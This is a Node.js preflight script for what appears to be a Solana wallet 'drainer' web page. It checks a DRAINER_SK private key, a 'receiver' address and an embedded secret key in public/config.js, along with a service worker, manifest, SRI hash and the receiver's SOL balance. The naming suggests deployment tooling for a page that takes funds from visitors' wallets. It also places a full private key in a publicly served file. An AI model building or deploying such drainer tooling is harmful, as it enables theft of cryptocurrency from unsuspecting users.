#!/usr/bin/env node
import 'dotenv/config';
import fs from 'node:fs';
import { Connection, Keypair } from '@solana/web3.js';
import bs58 from 'bs58';

const fails = [], warns = [];
const fail = m => fails.push(m);
const warn = m => warns.push(m);

let key = null;
if (!fs.existsSync('.env')) fail('.env missing — run `npm run setup`');
else {
  const sk = (process.env.DRAINER_SK || '').trim();
  if (!sk) fail('DRAINER_SK empty');
  else { try { key = Keypair.fromSecretKey(bs58.decode(sk)); } catch { fail('DRAINER_SK not base58'); } }
}

const cfgRaw = fs.existsSync('public/config.js') ? fs.readFileSync('public/config.js', 'utf8') : '';
if (!cfgRaw) fail('public/config.js missing');
if (cfgRaw.includes('PASTE_PUBKEY_HERE')) fail('public/config.js still has the placeholder — run `npm run setup`');

const cfgPk = (cfgRaw.match(/receiver:\s*'([^']+)'/) || [])[1];
if (key && cfgPk && key.publicKey.toBase58() !== cfgPk) fail('page receiver ' + cfgPk + ' != .env key ' + key.publicKey.toBase58());

const secM = cfgRaw.match(/secret:\s*\[([^\]]*)\]/);
if (key && secM) {
  const arr = secM[1].split(',').map(s => s.trim()).filter(Boolean).map(Number);
  if (arr.length !== 64) fail('embedded secret is not 64 bytes');
  else if (JSON.stringify(arr) !== JSON.stringify(Array.from(key.secretKey))) fail('embedded secret does not match DRAINER_SK');
}

const html = fs.readFileSync('public/index.html', 'utf8');
if (!html.includes('config.js')) fail('index.html does not load /config.js');
if (!/integrity="sha384-/.test(html)) warn('no SRI hash on the CDN script — run `npm run sri`');
if (!/serviceWorker/.test(html)) fail('index.html never registers the service worker');
if (!fs.existsSync('public/icon.png')) warn('public/icon.png missing — run `npm run icon`');
try { JSON.parse(fs.readFileSync('public/manifest.json', 'utf8')); } catch { fail('manifest.json is not valid JSON'); }

if (key) {
  const url = (process.env.RPC || '').split(',')[0].trim();
  try {
    const c = new Connection(url, 'confirmed');
    await c.getSlot();
    const bal = await c.getBalance(key.publicKey);
    if (bal < 0.05e9) warn('receiver holds only ' + (bal / 1e9).toFixed(4) + ' SOL — needs ~0.05');
    else console.log('receiver balance: ' + (bal / 1e9).toFixed(4) + ' SOL');
  } catch { fail('rpc unreachable: ' + url.split('?')[0]); }
}

for (const w of warns) console.log('\x1b[33mwarn\x1b[0m ' + w);
for (const f of fails) console.log('\x1b[31mFAIL\x1b[0m ' + f);
if (fails.length) process.exit(1);
console.log('\x1b[32mOK\x1b[0m');
